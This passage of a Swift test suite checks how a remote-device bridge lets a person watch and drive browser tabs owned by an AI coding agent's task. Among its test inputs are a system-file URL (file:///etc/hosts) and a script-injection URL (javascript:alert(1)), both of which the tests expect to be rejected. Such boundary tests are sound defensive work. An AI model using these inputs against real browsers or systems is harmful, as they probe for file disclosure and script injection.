        XCTAssertEqual(connection.calls.last { $0.method == "Page.captureScreenshot" }?.params["clip"]?["width"]?.doubleValue, 1280)
        connection.layout.ratio = 1
        connection.screenshotData = try XCTUnwrap(Self.makeSolidJPEG(width: 1280, height: 800))
        let earlier = connection.calls.count
        let whole = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 1280, maxHeight: 1600).get()
        XCTAssertEqual([whole.width, whole.height], [1280, 800])
        let pictures = connection.calls.dropFirst(earlier).filter { $0.method == "Page.captureScreenshot" }
        XCTAssertEqual(pictures.map { $0.params["clip"] == nil }, [true], "one picture of the whole view, also with a scroll bar")
        connection.screenshotData = nil
        connection.layout.ratio = 2
        connection.layout.width = 1280
        connection.scrollBars.width = 0
        connection.eventHandler?(.frame(tab: signIn.id, frame: Self.frame))
        XCTAssertEqual(signals.changes.filter { if case .tabPainted = $0 { true } else { false } }.count, 2,
                       "told again after the picture")

        let unwatched = connection.calls.count
        let clicked = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 320, y: 145), permit: RemoteTabPermit())
        XCTAssertNil(clicked)
        let sent = connection.calls.dropFirst(unwatched).filter { $0.method.hasPrefix("Input.") }
        XCTAssertEqual(sent.map(\.method), Array(repeating: "Input.dispatchMouseEvent", count: 3))
        XCTAssertEqual(sent.compactMap { $0.params["type"]?.stringValue }, ["mouseMoved", "mousePressed", "mouseReleased"])
        XCTAssertEqual(connection.calls.last?.params["x"]?.doubleValue, 320)
        XCTAssertNotNil(signIn.lastPersonUse, "the remote's input is the person's")
        let backspace = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .key("Backspace"), permit: RemoteTabPermit())
        XCTAssertNil(backspace)
        XCTAssertEqual(connection.calls.last { $0.params["type"]?.stringValue == "rawKeyDown" }?.params["commands"],
                       .array([.string("deleteBackward")]))
        let paste = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .key("Meta+v"), permit: RemoteTabPermit())
        XCTAssertEqual(paste?.code, .notAllowed, "the Mac's clipboard is not the person's")

        connection.eventHandler?(.passwordField(tab: signIn.id, isFocused: true))
        let focused = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(focused[1].passwordField, true)
        XCTAssertFalse(signIn.vaultFills.holdShownDocument(in: []))
        let before = connection.calls.count
        let typed = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .text("hunter2"), permit: RemoteTabPermit())
        XCTAssertNil(typed)
        let typing = connection.calls.dropFirst(before).map(\.method)
        XCTAssertEqual(typing.first, "Page.getFrameTree")
        XCTAssertEqual(typing.last, "Input.insertText")
        XCTAssertTrue(signIn.vaultFills.holdShownDocument(in: []))

        let camera = (1 << 62) | 3
        func ask(_ id: Int) {
            connection.eventHandler?(.permissionPrompt(tab: signIn.id, prompt: BrowserPermissionPrompt(
                id: id, origin: "https://github.com", permissions: ["camera", "microphone"])))
        }
        func answer(_ prompt: Int, _ given: RemoteTabPermissionAnswer, task: String? = nil) async -> RemoteError? {
            if case let .failure(error) = await bridge.answerTabPermission(taskID: task ?? taskID, tabID: tabID, prompt: prompt,
                                                                           answer: given, permit: RemoteTabPermit()) { return error }
            return nil
        }
        ask(camera)
        XCTAssertTrue(bridge.snapshot().tabPermissions)
        let asking = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(asking[1].permission, RemoteTabPermission(prompt: camera, origin: "https://github.com",
                                                                 permissions: ["camera", "microphone"]))
        XCTAssertEqual(asking[1].waiting, "permission")
        XCTAssertTrue(RemoteJSON.string(asking).contains(#""prompt":\#(camera)"#), "the number goes whole")
        let foreignAnswer = await answer(camera, .allow, task: other.id.uuidString)
        XCTAssertEqual(foreignAnswer?.code, .notFound, "another task's tab")
        let allowed = await answer(camera, .allow)
        XCTAssertNil(allowed)
        XCTAssertTrue(connection.sent.contains(.permissionResult(tab: signIn.id, prompt: camera, result: .allow)))
        XCTAssertNil(signIn.permissionPrompt)
        let answeredAgain = await answer(camera, .block)
        XCTAssertEqual(answeredAgain?.code, .notFound)
        ask(camera + 1)
        let stale = await answer(camera, .block)
        XCTAssertEqual(stale?.code, .notFound, "an answer to the last prompt never reaches a newer one")
        XCTAssertEqual(signIn.permissionPrompt?.id, camera + 1)
        XCTAssertFalse(connection.sent.contains(.permissionResult(tab: signIn.id, prompt: camera, result: .block)))
        XCTAssertFalse(connection.sent.contains(.permissionResult(tab: signIn.id, prompt: camera + 1, result: .block)))
        signIn.answerPermission(.allow, to: camera)
        XCTAssertEqual(signIn.permissionPrompt?.id, camera + 1, "a bar still drawn for the last prompt answers nothing")
        XCTAssertFalse(connection.sent.contains(.permissionResult(tab: signIn.id, prompt: camera + 1, result: .allow)))

        let back = await bridge.tabInput(taskID: taskID, tabID: tabID, input: RemoteTabInput(kind: .navigate, action: "back"), permit: RemoteTabPermit())
        XCTAssertNil(back)
        XCTAssertTrue(connection.sent.contains(.navigation(tab: signIn.id, action: .back)))
        connection.eventHandler?(.chromiumWindow(isShown: true, titles: ["Use a passkey"], kinds: ["passkey"], ids: [4],
                                                 tabs: [signIn.id]))
        let underWindow = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 10, y: 10), permit: RemoteTabPermit())
        XCTAssertEqual(underWindow?.code, .notAllowed)
        let answerUnderWindow = await answer(camera + 1, .allow)
        XCTAssertEqual(answerUnderWindow?.code, .notAllowed, "the window over the page is answered on the Mac first")
        let foreign = await bridge.tabInput(taskID: other.id.uuidString, tabID: tabID, input: .click(x: 10, y: 10), permit: RemoteTabPermit())
        XCTAssertEqual(foreign?.code, .notFound)

        let underDialog = await bridge.openTab(taskID: taskID, tabID: tabID, address: "localhost:3000", permit: RemoteTabPermit())
        if case let .failure(error) = underDialog { XCTAssertEqual(error.code, .notAllowed) }
        else { XCTFail("An address opened under a passkey window") }
        let closeUnderDialog = await bridge.closeTab(taskID: taskID, tabID: tabID, permit: RemoteTabPermit())
        XCTAssertEqual(closeUnderDialog?.code, .notAllowed)
        connection.eventHandler?(.chromiumWindow(isShown: false, titles: [], kinds: [], ids: [], tabs: []))
        let dismissed = await answer(camera + 1, .dismiss)
        XCTAssertNil(dismissed)
        XCTAssertTrue(connection.sent.contains(.permissionResult(tab: signIn.id, prompt: camera + 1, result: .dismiss)))
        let foreignClose = await bridge.closeTab(taskID: other.id.uuidString, tabID: tabID, permit: RemoteTabPermit())
        XCTAssertEqual(foreignClose?.code, .notFound)
        let revoked = RemoteTabPermit()
        revoked.revoke()
        let unopened = await bridge.openTab(taskID: taskID, tabID: nil, address: "https://example.com", permit: revoked)
        if case let .failure(error) = unopened { XCTAssertEqual(error.code, .notAllowed) }
        else { XCTFail("A cancelled watch opened a tab") }
        for address in ["file:///etc/hosts", "javascript:alert(1)", "mailto:test@example.com"] {
            let rejected = await bridge.openTab(taskID: taskID, tabID: nil, address: address, permit: RemoteTabPermit())
            if case .success = rejected { XCTFail("Opened an address outside the remote boundary") }
        }
        let navigation = try await bridge.openTab(taskID: taskID, tabID: tabID,
                                                  address: "localhost:3000/preview", permit: RemoteTabPermit()).get()
        XCTAssertEqual(navigation, tabID)
        XCTAssertTrue(connection.sent.contains(.navigate(tab: signIn.id, url: "http://localhost:3000/preview")))
        let closed = await bridge.closeTab(taskID: taskID, tabID: tabID, permit: RemoteTabPermit())
        XCTAssertNil(closed)
        XCTAssertTrue(connection.sent.contains(.requestClose(tab: signIn.id)))

        await bridge.setWatchedTabs([])
        try await waitUntilAsync { connection.visibility(of: signIn).last == true }
        let told = signals.changes.count
        connection.eventHandler?(.frame(tab: signIn.id, frame: Self.frame))
        connection.eventHandler?(.title(tab: signIn.id, title: "GitHub"))
        XCTAssertEqual(signals.changes.count, told, "a tab no one watches tells nothing")
    }

    func testOnlyALongMovementSendsCoarserPictures() async throws {
        let task = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-quality", directoryHint: .isDirectory),
                                 runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Watch a page move")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let tab = try client.openTab(forSession: task.id, url: "https://example.com", viewport: .offscreenDefault)
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func nextQuality() async throws -> Int64? {
            _ = try await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640).get()
            return connection.calls.last { $0.method == "Page.captureScreenshot" }?.params["quality"]?.integerValue
        }
        for _ in 0..<3 {
            let quality = try await nextQuality()
            XCTAssertEqual(quality, RemoteTabBridge.jpegQuality, "a short movement keeps the sharp picture")
        }
        let usual = RemoteTabBridge.coarseAfter
        RemoteTabBridge.coarseAfter = .zero
        defer { RemoteTabBridge.coarseAfter = usual }
        var quality: Int64?
        for _ in 0..<20 where quality != RemoteTabBridge.motionJPEGQuality { quality = try await nextQuality() }
        XCTAssertEqual(quality, RemoteTabBridge.motionJPEGQuality)
    }

    func testATextFieldThatTakesFocusIsListedForTheDevicesKeyboard() async throws {
        let settle = RemoteTabBridge.tapSettle
        RemoteTabBridge.tapSettle = .milliseconds(30)
        defer { RemoteTabBridge.tapSettle = settle }
        let task = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-keyboard", directoryHint: .isDirectory),
                                 runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Sign in")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        let tab = try client.openTab(forSession: task.id, url: "https://github.com/login", viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func listed() async throws -> RemoteBrowserTab {
            let tabs = try await bridge.browserTabs(taskID: taskID).get()
            return try XCTUnwrap(tabs.first)
        }
        func told() -> Int { signals.changes.filter { $0 == .browserTabs(taskID) }.count }
        func focus(_ field: BrowserEditableField?, moved: Bool = true) {
            connection.eventHandler?(.editableField(tab: tab.id, kind: field?.rawValue ?? 0, focusMoved: moved))
        }
        func tap() async {
            let refusal = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 20, y: 20), permit: RemoteTabPermit())
            XCTAssertNil(refusal)
        }

        var entry = try await listed()
        XCTAssertNil(entry.editableField)
        XCTAssertNil(entry.editableFocusCount)
        let quiet = told()
        focus(.email)
        XCTAssertEqual(told(), quiet + 1, "the list is told")
        entry = try await listed()
        XCTAssertEqual([entry.editableField, entry.inputMode, entry.editableFocusCount] as [AnyHashable?], [true, "email", 1])
        focus(.text)
        focus(.text, moved: false)
        entry = try await listed()
        XCTAssertEqual([entry.editableField, entry.inputMode, entry.editableFocusCount] as [AnyHashable?], [true, nil, 2])

        await tap()
        try await waitUntil { try await listed().editableFocusCount == 3 }
        await tap()
        focus(nil)
        try await Task.sleep(for: .milliseconds(120))
        entry = try await listed()
        XCTAssertNil(entry.editableField)
        XCTAssertNil(entry.editableFocusCount)
        XCTAssertNil(entry.inputMode)
        await tap()
        try await Task.sleep(for: .milliseconds(120))
        XCTAssertEqual(tab.editableFocusCount, 3)

        connection.eventHandler?(.passwordField(tab: tab.id, isFocused: true))
        focus(.password)
        entry = try await listed()
        XCTAssertEqual([entry.passwordField, entry.editableField, entry.inputMode, entry.editableFocusCount] as [AnyHashable?],
                       [true, true, "password", 4])
        connection.eventHandler?(.discarded(tab: tab.id))
        entry = try await listed()
        XCTAssertNil(entry.editableField)
    }

    func testATabTheAgentHoldsKeepsARemoteDevicesInputAndSizeUntilItTakesControl() async throws {
        let task = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-hold", directoryHint: .isDirectory),
                                 runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Publish the notes")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        connection.copiedText = "notes"
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        let tab = try client.openTab(forSession: task.id, url: "https://github.com/acme/web", viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/acme/web"))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        let permit = RemoteTabPermit()
        func input(_ input: RemoteTabInput) async -> RemoteError? {
            await bridge.tabInput(taskID: taskID, tabID: tabID, input: input, permit: permit)
        }
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        let free = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertNil(free.first?.agentHolding)
        XCTAssertNil(free.first?.agentDriving)

        client.noteAgentActivity(on: tab)
        XCTAssertTrue(tab.isAgentHolding)
        try await waitUntil { signals.changes.contains { if case .browserTabs(taskID) = $0 { true } else { false } } }
        let held = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(held.first?.agentHolding, true)
        XCTAssertEqual(held.first?.agentDriving, true)

        for refused in [RemoteTabInput.click(x: 5, y: 5), RemoteTabInput(kind: .mouse, x: 5, y: 5, action: "down"),
                        RemoteTabInput(kind: .scroll, x: 5, y: 5, deltaY: 40), .text("x"), .key("Enter"), .key("Meta+x")] {
            let refusal = await input(refused)
            XCTAssertEqual(refusal?.code, .notAllowed, "\(refused)")
        }
        XCTAssertFalse(connection.calls.contains { $0.method.hasPrefix("Input.") }, "nothing reached the page")
        let copied = await input(.key("Meta+c"))
        XCTAssertNil(copied)
        XCTAssertTrue(tab.isAgentHolding, "a copy leaves the hold")

        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID,
                                                    viewport: RemoteTabViewport(width: 390, height: 844, mobile: true))])
        try await Task.sleep(for: .milliseconds(200))
        XCTAssertNil(tab.emulation, "the agent's page keeps its layout")
        XCTAssertFalse(connection.calls.contains { $0.method == "Emulation.setDeviceMetricsOverride" })

        XCTAssertEqual(tab.visiblePanelCount, 0, "no panel shows the tab here")
        XCTAssertNil(client.personUse(of: tab), "watching alone does not make the tab the person's")
        let taken = await bridge.takeTabControl(taskID: taskID, tabID: tabID, permit: permit)
        XCTAssertNil(taken)
        XCTAssertFalse(tab.isAgentHolding)
        XCTAssertTrue(tab.isDrivenByRemote)
        XCTAssertNotNil(client.personUse(of: tab), "the agent's tools hear the person took the tab from the device")
        let released = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertNil(released.first?.agentHolding)
        try await waitUntilAsync { tab.emulation?.owner == .remote && tab.emulation?.width == 390 }
        let clicked = await input(.click(x: 5, y: 5))
        XCTAssertNil(clicked)
        XCTAssertTrue(connection.calls.contains { $0.method == "Input.dispatchMouseEvent" })
        let again = await bridge.takeTabControl(taskID: taskID, tabID: tabID, permit: permit)
        XCTAssertNil(again, "a tab the agent does not hold is left as it is")
        await bridge.setWatchedTabs([])
    }

    func testAPrintDialogIsTheWaitOfTheTabThatOpenedItAndItsDeviceCancelsIt() async throws {
        let task = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-print", directoryHint: .isDirectory),
                                 runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Print the invoice")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
        let tab = try client.openTab(forSession: task.id, url: "https://example.com/invoice", viewport: .offscreenDefault)
        _ = try client.newTab(forSession: task.id, url: "https://example.com/other", viewport: .offscreenDefault, select: false)
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        let phone = RemoteTabPermit(), laptop = RemoteTabPermit()
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        func waits() async throws -> [String?] { try await bridge.browserTabs(taskID: taskID).get().map(\.waiting) }
        func printDialog(_ shown: Bool) {
            connection.eventHandler?(.chromiumWindow(isShown: shown, titles: shown ? ["Print"] : [], kinds: shown ? ["print"] : [],
                                                     ids: shown ? [9] : [], tabs: shown ? [-1] : []))
        }
        func closes() -> [BrowserHostCommand] {
            connection.sent.filter { if case .closeChromiumWindows = $0 { true } else { false } }
        }

        connection.onCall = { if $0 == "Input.dispatchMouseEvent" { connection.holdsPage = true } }
        let clicking = Task { await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: phone) }
        try await waitUntil { connection.holdsPage }
        connection.onCall = nil
        printDialog(true)
        let printing = try await waits()
        XCTAssertEqual(printing, [RemoteProtocol.printWait, nil], "the tab whose input came last opened it")
        XCTAssertNil(client.personWait(of: tab), "the Mac's own waits are unchanged")
        let started = ContinuousClock.now
        let typed = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .text("x"), permit: phone)
        XCTAssertEqual(typed?.code, .notAllowed, "the page answers no input while its print dialog holds it")
        let reloaded = await bridge.tabInput(taskID: taskID, tabID: tabID, input: RemoteTabInput(kind: .navigate, action: "reload"),
                                             permit: phone)
        XCTAssertNil(reloaded, "the toolbar still works")
        let addressed = await bridge.openTab(taskID: taskID, tabID: tabID, address: "https://example.com/next", permit: phone)
        XCTAssertEqual(try? addressed.get(), tabID)
        XCTAssertLessThan(ContinuousClock.now - started, .seconds(2), "nothing waits on the held page")
        let byOther = await bridge.cancelTabPrint(taskID: taskID, tabID: tabID, permit: laptop)
        XCTAssertEqual(byOther?.code, .notAllowed, "another device did not open it")
        XCTAssertTrue(closes().isEmpty)
        let cancelled = await bridge.cancelTabPrint(taskID: taskID, tabID: tabID, permit: phone)
        XCTAssertNil(cancelled)
        XCTAssertEqual(closes(), [.closeChromiumWindows(tabs: [-1])], "only windows of no tab, the print dialog's")
        let clicked = await clicking.value
        XCTAssertNil(clicked, "the input that opened the dialog was taken")
        printDialog(false)
        let closed = try await waits()
        XCTAssertEqual(closed, [nil, nil])
        let gone = await bridge.cancelTabPrint(taskID: taskID, tabID: tabID, permit: phone)
        XCTAssertEqual(gone?.code, .notFound)

        tab.notePersonInput()
        printDialog(true)
        let onTheMac = try await waits()
        XCTAssertEqual(onTheMac, [RemoteProtocol.printWait, nil])
        let notTheDevices = await bridge.cancelTabPrint(taskID: taskID, tabID: tabID, permit: phone)
        XCTAssertEqual(notTheDevices?.code, .notAllowed, "printed at the Mac: the device sees it but does not cancel it")
        printDialog(false)

        let again = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: phone)
        XCTAssertNil(again)
        connection.eventHandler?(.chromiumWindow(isShown: true, titles: ["Print", "Passkey"], kinds: ["print", "passkey"],
                                                 ids: [9, 10], tabs: [-1, -1]))
        let besidePasskey = await bridge.cancelTabPrint(taskID: taskID, tabID: tabID, permit: phone)
        XCTAssertEqual(besidePasskey?.code, .notAllowed, "closing windows of no tab would take the passkey window too")
        XCTAssertEqual(closes().count, 1)
        printDialog(false)

        let onceMore = await bridge.tabInput(taskID: taskID, tabID: tabID, input: .click(x: 5, y: 5), permit: phone)
        XCTAssertNil(onceMore)
        connection.eventHandler?(.chromiumWindow(isShown: true, titles: ["Print", "Passkey"], kinds: ["print", "passkey"],
                                                 ids: [11, 12], tabs: [tab.id, -1]))
        let named = try await waits()
        XCTAssertEqual(named, [RemoteProtocol.printWait, nil])
        let namedCancelled = await bridge.cancelTabPrint(taskID: taskID, tabID: tabID, permit: phone)
        XCTAssertNil(namedCancelled, "a print window that names its tab is closed alone")
        XCTAssertEqual(closes().last, .closeChromiumWindows(tabs: [tab.id]))
        printDialog(false)
        let engineless = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { nil }))
        let noEngine = await engineless.cancelTabPrint(taskID: taskID, tabID: tabID, permit: phone)
        XCTAssertEqual(noEngine?.code, .unavailable)
        XCTAssertNil(client.printTab)
        await bridge.setWatchedTabs([])
    }

    func testTheAgentMarkOfATabAlreadyDrivenEndsOnTimeForAWatcher() async throws {
        let window = BrowserTab.agentDrivingWindow
        BrowserTab.agentDrivingWindow = .milliseconds(400)
        defer { BrowserTab.agentDrivingWindow = window }
        let task = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/remote-bridge-mark", directoryHint: .isDirectory),
                                 runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Publish the notes")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(client: { client }))
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        let tab = try client.openTab(forSession: task.id, url: "https://github.com/acme/web", viewport: .offscreenDefault)
        let taskID = task.id.uuidString
        client.noteAgentActivity(on: tab)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tab.key.uuidString)])
        let driven = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(driven.first?.agentDriving, true)
        try await waitUntil { signals.changes.contains { if case .browserTabs(taskID) = $0 { true } else { false } } }
        let ended = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertNil(ended.first?.agentDriving)
        await bridge.setWatchedTabs([])
    }

    func testARemoteDeviceDrivesOnlyWhatThePanelWouldAndSizesTheTabAsAPhone() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-tab-files-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        try Data("<p>notes</p>".utf8).write(to: folder.appending(path: "notes.html"))
        let task = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                 title: "Sign in")
        let model = try Self.model(sessions: [task], transcripts: [:])
        let connection = AnsweringHostConnection()
        let client = BrowserHostClient(idleGrace: .seconds(60), agentVisibleWindow: .milliseconds(20)) { connection }
        let apps = RecordingExternalApps()
        client.externalApps = apps
        let bridge = AppModelRemoteBridge(model: model, browser: RemoteTabBridge.Environment(
            client: { client }, usesMacEditingCommands: true, marksTypedSecrets: { true }))
        let tab = try client.openTab(forSession: task.id, url: "https://github.com/login", viewport: .offscreenDefault)
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))
        let taskID = task.id.uuidString, tabID = tab.key.uuidString
        func input(_ input: RemoteTabInput, permit: RemoteTabPermit = RemoteTabPermit()) async -> RemoteError? {
            await bridge.tabInput(taskID: taskID, tabID: tabID, input: input, permit: permit)
        }

        for key in ["a", "Shift+A", "Enter", "Shift+Tab", "Meta+a", "Alt+Backspace", "Meta+ArrowLeft", "Meta+z", "PageDown"] {
            let refusal = await input(.key(key))
            XCTAssertNil(refusal, key)
        }
        for key in ["Meta+v", "Control+v", "Shift+Insert", "Meta+Shift+v", "Meta+Alt+Shift+v", "Control+Shift+v", "Control+c",
                    "Meta+Shift+c", "Control+x", "Shift+Delete", "Control+y", "Insert", "Control+Insert", "F5"] {
            let refusal = await input(.key(key))
            XCTAssertEqual(refusal?.code, .notAllowed, key)
        }

        connection.eventHandler?(.passwordField(tab: tab.id, isFocused: true))
        var before = connection.calls.count
        let keyed = await input(.key("s"))
        XCTAssertNil(keyed)
        XCTAssertEqual(connection.calls.dropFirst(before).first?.method, "Page.getFrameTree", "marked before the key")
        connection.answersFrameTree = false
        connection.eventHandler?(.newDocument(tab: tab.id, url: "https://github.com/login"))
        before = connection.calls.count
        let unmarked = await input(.text("hunter2"))
        XCTAssertEqual(unmarked?.code, .unavailable)
        XCTAssertFalse(connection.calls.dropFirst(before).contains { $0.method == "Input.insertText" }, "nothing typed unprotected")
        let unmarkedKey = await input(.key("x"))
        XCTAssertEqual(unmarkedKey?.code, .unavailable)
        connection.answersFrameTree = true
        connection.eventHandler?(.passwordField(tab: tab.id, isFocused: false))

        let ended = RemoteTabPermit()
        ended.revoke()
        before = connection.calls.count
        let late = await input(.click(x: 5, y: 5), permit: ended)
        XCTAssertEqual(late?.code, .notAllowed)
        XCTAssertEqual(connection.calls.count, before)

        connection.eventHandler?(.chromiumWindow(isShown: true, titles: ["Sign in"], kinds: ["signIn"], ids: [7], tabs: [-1]))
        for refused in [RemoteTabInput.click(x: 5, y: 5), RemoteTabInput(kind: .navigate, action: "back")] {
            let refusal = await input(refused)
            XCTAssertEqual(refusal?.code, .notAllowed, "\(refused)")
        }
        XCTAssertFalse(connection.sent.contains(.navigation(tab: tab.id, action: .back)))
        connection.eventHandler?(.chromiumWindow(isShown: false, titles: nil))

        let clicked = await input(.click(x: 5, y: 5))
        XCTAssertNil(clicked)
        connection.eventHandler?(.externalApp(tab: tab.id, request: BrowserExternalAppRequest(
            url: "mailto:team@example.test", origin: "https://github.com", userGesture: true, remembered: false)))
        XCTAssertTrue(apps.opened.isEmpty, "a remote click's mailto: waits for the Mac")
        XCTAssertNotNil(tab.externalAppQuestion)

        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        connection.eventHandler?(.address(tab: tab.id, url: folder.appending(path: "notes.html").absoluteString))
        let own = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        XCTAssertNotNil(try? own.get())
        connection.eventHandler?(.address(tab: tab.id, url: "file:///etc/hosts"))
        let outside = await bridge.captureTab(taskID: taskID, tabID: tabID, maxWidth: 640, maxHeight: 640)
        guard case let .failure(refused) = outside else { return XCTFail("A file outside the task's was pictured") }
        XCTAssertEqual(refused.code, .notAllowed)
        let drivenOutside = await input(.click(x: 5, y: 5))
        XCTAssertEqual(drivenOutside?.code, .notAllowed)
        let listedOutside = try await bridge.browserTabs(taskID: taskID).get()
        XCTAssertEqual(listedOutside.first?.url, "file://")
        connection.eventHandler?(.address(tab: tab.id, url: "https://github.com/login"))

        func metrics() -> [JSONValue] {
            connection.calls.filter { $0.method == "Emulation.setDeviceMetricsOverride" || $0.method == "Emulation.clearDeviceMetricsOverride" }
                .map { $0.method == "Emulation.clearDeviceMetricsOverride" ? .string("cleared") : $0.params["width"] ?? .null }
        }
        let phone = RemoteTabViewport(width: 390, height: 844, mobile: true)
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        try await waitUntilAsync { tab.emulation?.owner == .remote && metrics().last == .integer(390) }
        XCTAssertEqual(tab.emulation?.mobile, true)
        XCTAssertTrue(connection.calls.contains { $0.method == "Emulation.setTouchEmulationEnabled" && $0.params["enabled"] == .bool(true) })
        try await waitUntilAsync {
            connection.calls.contains { $0.method == "Emulation.setUserAgentOverride" && $0.params["userAgent"]?.stringValue?.contains("Android") == true }
        }
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID)])
        try await waitUntilAsync { tab.emulation == nil && metrics().last == .string("cleared") }

        tab.noteAgentActivity()
        try await tab.emulate(BrowserViewportEmulation(width: 1024, height: 768, owner: .agent))
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        try await waitUntilAsync { tab.emulation?.owner == .remote }
        await bridge.setWatchedTabs([])
        try await waitUntilAsync { tab.emulation?.owner == .agent && metrics().last == .integer(1024) }
        await bridge.setWatchedTabs([RemoteTabWatch(taskID: taskID, tabID: tabID, viewport: phone)])
        try await waitUntilAsync { tab.emulation?.owner == .remote }
        await tab.endAgentEmulation()
        XCTAssertEqual(tab.emulation?.owner, .remote, "the agent's turn ending leaves the phone's size")
        tab.noteAgentActivity()
        try await tab.emulate(BrowserViewportEmulation(width: 1024, height: 768, owner: .agent))
        await tab.endAgentEmulation()
        XCTAssertEqual(tab.emulation?.owner, .remote)
        XCTAssertEqual(metrics().last, .integer(390))
        await bridge.setWatchedTabs([])
        try await waitUntilAsync { tab.emulation == nil && metrics().last == .string("cleared") }

        tab.noteAgentActivity()
        try await tab.emulate(BrowserViewportEmulation(width: 1024, height: 768, owner: .agent))
        connection.refuses = ["Emulation.clearDeviceMetricsOverride"]
        await tab.endAgentEmulation()
        XCTAssertNil(tab.emulation)
        let sentBefore = metrics().count
        connection.refuses = []
        client.attachPanel(to: tab)
        try await waitUntilAsync { metrics().count == sentBefore + 1 && metrics().last == .string("cleared") }
        client.attachPanel(to: tab)
        try await Task.sleep(for: .milliseconds(50))
        XCTAssertEqual(metrics().count, sentBefore + 1, "settled metrics are not sent again")
    }

    func testARemoteDevicesInputHoldsAcrossMovesPopupsDownloadsAndSizes() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-tab-moves-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        try Data("<p>notes</p>".utf8).write(to: folder.appending(path: "notes.html"))
        let inside = folder.appending(path: "notes.html").absoluteString
